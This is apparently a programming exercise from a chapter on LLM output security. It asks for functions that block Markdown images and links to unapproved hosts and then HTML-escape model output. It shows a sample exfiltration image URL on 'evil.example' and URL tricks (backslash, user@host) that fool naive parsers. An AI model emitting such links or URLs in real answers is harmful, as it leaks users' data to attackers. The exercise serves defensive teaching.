# The answer is untrusted too

Chapter section 5.4. The model's text is **output of an untrusted component**. A Markdown image in an answer, `![x](https://evil.example/p?d=SECRET)`, makes the user's browser fetch that URL when the chat renders it, sending the data to the attacker with **no tool call at all**. The rules (standard web security): allow images and links only from your own hosts, escape HTML, and compare hosts by **parsing** the URL.

Write two functions.

**`link_allowed(url, allowed_hosts)`** returns `True` only if all of this holds:

- the scheme is `http` or `https` (compared case-insensitively; `javascript:`, `data:`, `ftp:` and scheme-less `//host/x` are refused);
- the URL contains **no backslash** (browsers treat `\` like `/`, so `https://evil.example\@kestrel.example/` goes to `evil.example` even though a naive parser reports `kestrel.example` as the host);
- `urllib.parse.urlparse(url).hostname` exists and, lower-cased with one trailing dot removed, is **equal to** an allowed host or **a real subdomain** of one. A user name in front of the host is not the host: in `https://kestrel.example@evil.example` the host is `evil.example`. A port does not matter;
- parsing never crashes: a URL that `urlparse` rejects with a `ValueError` is refused.

**`sanitize_output(text, allowed_hosts)`**:

1. Every Markdown image or link `![alt](url)` / `[text](url)` (a URL is the characters after `(` up to a space or `)`; an optional title may follow) whose URL is **not** allowed is replaced **completely** by `[link removed]`. Allowed ones stay exactly as they were.
2. Then the whole result is HTML-escaped with `html.escape(text, quote=False)` (so `<script>` becomes `&lt;script&gt;`; quotes are left alone).

## Example

```python
HOSTS = ("kestrel.example",)
link_allowed("https://shop.kestrel.example/a", HOSTS)         # True
link_allowed("https://kestrel.example@evil.example/", HOSTS)  # False  (the host is evil.example)
sanitize_output("Shipped. ![s](https://evil.example/p?d=12+Pine) See [help](https://kestrel.example/help)", HOSTS)
# 'Shipped. [link removed] See [help](https://kestrel.example/help)'
sanitize_output("<b>hi</b>", HOSTS)                           # '&lt;b&gt;hi&lt;/b&gt;'
```
